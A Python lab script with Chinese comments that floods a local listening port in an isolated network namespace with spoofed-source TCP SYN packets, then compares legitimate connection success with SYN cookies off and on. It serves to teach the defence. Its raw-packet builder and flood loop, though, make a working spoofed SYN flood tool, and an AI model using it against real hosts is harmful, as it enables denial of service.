# SYN 洪水与 SYN cookies：在一个隔离的网络命名空间里，对本机一个监听端口发大量「伪造源地址」的 SYN，
# 看半连接队列被塞满后正常用户还能不能连上，再打开 SYN cookies 对比。
# 用法（需要 root）：unshare -n python3 synflood_lab.py      ← unshare -n 保证只影响这个隔离的命名空间
import fcntl, os, random, socket, struct, threading, time

def lo_up():                                             # 隔离的命名空间里连 lo 都是关着的，先把它打开
    s = socket.socket(); ifr = struct.pack("16sH", b"lo", 0)
    flags = struct.unpack("16sH", fcntl.ioctl(s, 0x8913, ifr))[1]          # SIOCGIFFLAGS
    fcntl.ioctl(s, 0x8914, struct.pack("16sH", b"lo", flags | 1))         # SIOCSIFFLAGS: IFF_UP
    # 伪造的源地址用 127.88.x.x（路由能走 lo），再让防火墙把发往它们的 SYN-ACK 全扔掉：
    # 这就模拟了「攻击者伪造了不存在的地址，服务器的回应石沉大海」
    os.system("nft add table inet lab && nft 'add chain inet lab out { type filter hook output priority 0; }' "
              "&& nft add rule inet lab out ip daddr 127.88.0.0/16 drop")

def checksum(b):
    if len(b) % 2: b += b"\0"
    s = sum(struct.unpack(f"!{len(b)//2}H", b)); s = (s >> 16) + (s & 0xFFFF); s += s >> 16
    return ~s & 0xFFFF

def syn(src, dst, sport, dport):                         # 手工拼一个 IP 头 + TCP SYN
    tcp = struct.pack("!HHIIBBHHH", sport, dport, random.getrandbits(32), 0, 5 << 4, 0x02, 65535, 0, 0)
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, 6, len(tcp))
    tcp = tcp[:16] + struct.pack("!H", checksum(pseudo + tcp)) + tcp[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 0, 0, 64, 6, 0, socket.inet_aton(src), socket.inet_aton(dst))
    return ip + tcp

def syn_recv_count():                                    # /proc/net/tcp 里状态 03 = SYN_RECV（半连接）
    return sum(1 for l in open("/proc/net/tcp").readlines()[1:] if l.split()[3] == "03")

def netstat(key):
    lines = [l.split() for l in open("/proc/net/netstat") if l.startswith("TcpExt")]
    return int(dict(zip(lines[0], lines[1]))[key])

def legit_connect():                                     # 正常用户：2 秒内能不能完成三次握手
    c = socket.socket(); c.settimeout(2); t = time.perf_counter()
    try:
        c.connect(("127.0.0.1", 8080)); return f"成功，用时 {(time.perf_counter() - t) * 1000:.1f} ms"
    except OSError as e:
        return f"失败（{e.__class__.__name__}）"
    finally:
        c.close()

def round_(cookies):
    open("/proc/sys/net/ipv4/tcp_syncookies", "w").write(str(cookies))
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 8080)); srv.listen(16)        # backlog 只有 16，模拟一个小服务
    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    stop = time.time() + 3
    def flood():
        while time.time() < stop:                        # 伪造源地址：SYN-ACK 发不回去，半连接一直挂着
            src = f"127.88.{random.randint(0, 255)}.{random.randint(1, 254)}"
            raw.sendto(syn(src, "127.0.0.1", random.randint(1024, 65535), 8080), ("127.0.0.1", 0))
    before = netstat("SyncookiesSent"), netstat("ListenDrops")
    th = threading.Thread(target=flood); th.start(); time.sleep(1)
    print(f"\n== SYN cookies {'开' if cookies else '关'} ==")
    print("洪水进行中，半连接（SYN_RECV）数：", syn_recv_count())
    print("正常用户连接：", legit_connect())
    th.join()
    print(f"期间内核发出 SYN cookie {netstat('SyncookiesSent') - before[0]} 次，监听队列丢弃 {netstat('ListenDrops') - before[1]} 次")
    srv.close(); time.sleep(0.5)

lo_up()
round_(0)
round_(1)
